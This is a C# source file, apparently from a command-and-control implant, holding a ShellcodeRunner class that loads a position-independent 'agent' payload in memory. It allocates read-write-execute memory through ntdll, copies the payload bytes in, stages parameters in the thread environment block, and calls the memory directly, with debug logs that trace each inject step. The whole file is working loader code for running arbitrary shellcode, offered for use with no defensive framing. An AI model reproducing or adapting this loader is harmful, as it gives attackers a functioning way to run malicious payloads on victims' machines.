using System;
using System.Runtime.InteropServices;

namespace CSharpAgent
{
    internal static class ShellcodeRunner
    {
        internal static void RunPayload(byte[] bytes)
        {
            // [inj n] marks every inject step: a native crash in the stub walk or the payload
            // kills the process without unwinding, so the LAST [inj n] a vanished run showed
            // names the killer. ARM64 is detected at runtime (IntPtr.Size alone can't separate
            // it from x64) to select the right execution stub.

            NtdllApi ntdll;
            if(!NtdllApi.TryCreateNtdll(out ntdll))
                throw new InvalidOperationException("Failed to create Ntdll instance");

            SYSTEM_INFO sysInfo = new SYSTEM_INFO();
            ntdll.GetNativeSystemInfo(ref sysInfo);
            bool isArm64 = sysInfo.wProcessorArchitecture == 12 && IntPtr.Size == 8;
            IntPtr tebAddress = PebWalker.GetTebAddress();
          
#if DEBUG
            Logger.Info("[inj 1] arch - {0}, TEB via PebWalker, {1} payload bytes",
                isArm64 ? "ARM64" : IntPtr.Size == 8 ? "x86_64" : "i386", bytes.Length);
#endif
            if (tebAddress == IntPtr.Zero)
                throw new InvalidOperationException("GetTebAddress failed — no executable memory for the TEB stub");
            IntPtr pMemory = IntPtr.Zero;
            UIntPtr regionSize = (UIntPtr)bytes.Length;

#if DEBUG
            Logger.Info("[inj 2] alloc - NtAllocateVirtualMemory commit+reserve {0} bytes RWX", bytes.Length);
#endif
            var nt = ntdll.NtAllocateVirtualMemory(
                new IntPtr(-1),
                ref pMemory,
                IntPtr.Zero,
                ref regionSize,
                0x1000 | 0x2000,
                0x40
            );
#if DEBUG
            Logger.Info("[inj 3] alloc result - NTSTATUS 0x{0:X8}, base 0x{1:X}, region {2} bytes",
                (uint)nt, (ulong)pMemory.ToInt64(), regionSize.ToUInt64());
#endif
            if (pMemory == IntPtr.Zero)
                throw new InvalidOperationException("NtAllocateVirtualMemory failed — NTSTATUS 0x" + ((uint)nt).ToString("X8"));

            Marshal.Copy(bytes, 0, pMemory, bytes.Length);

            if (isArm64)
               ntdll.NtFlushInstructionCache(new IntPtr(-1), pMemory, (UIntPtr)bytes.Length);

            IntPtr parametersMemory = Marshal.AllocHGlobal(Marshal.SizeOf(typeof(Parameters)));
            Parameters parameters = new Parameters
            {
                InjectorVersion = uint.MaxValue,
                InjectorCompilationType = 100
            };
            Marshal.StructureToPtr(parameters, parametersMemory, false);

            int offset = (IntPtr.Size == 8) ? 0x50 : 0x28;
            Marshal.WriteIntPtr(tebAddress, offset, parametersMemory);
#if DEBUG
            Logger.Info("[inj 4] staged - payload copied, parameters written to TEB+0x{0:X} (0x{1:X}) - handoff ready",
                (uint)offset, (ulong)parametersMemory.ToInt64());
#endif

            var entry = (EntryDelegate)Marshal.GetDelegateForFunctionPointer(pMemory, typeof(EntryDelegate));
#if DEBUG
            Logger.Info("[inj 5] entry - CALLING the PIC agent at 0x{0:X} - this thread is the WS agent's " +
                "from now on; if the process VANISHES after this line, the payload crashed natively " +
                "(no managed catch can fire)", (ulong)pMemory.ToInt64());
#endif
            entry(uint.MaxValue);
#if DEBUG
            Logger.Info("[inj 6] entry RETURNED - unexpected, the PIC agent returned immediately " +
                "(early bail on this box?); the reply reports status 0 anyway");
#endif
            Marshal.FreeHGlobal(parametersMemory);
        }
    }
}
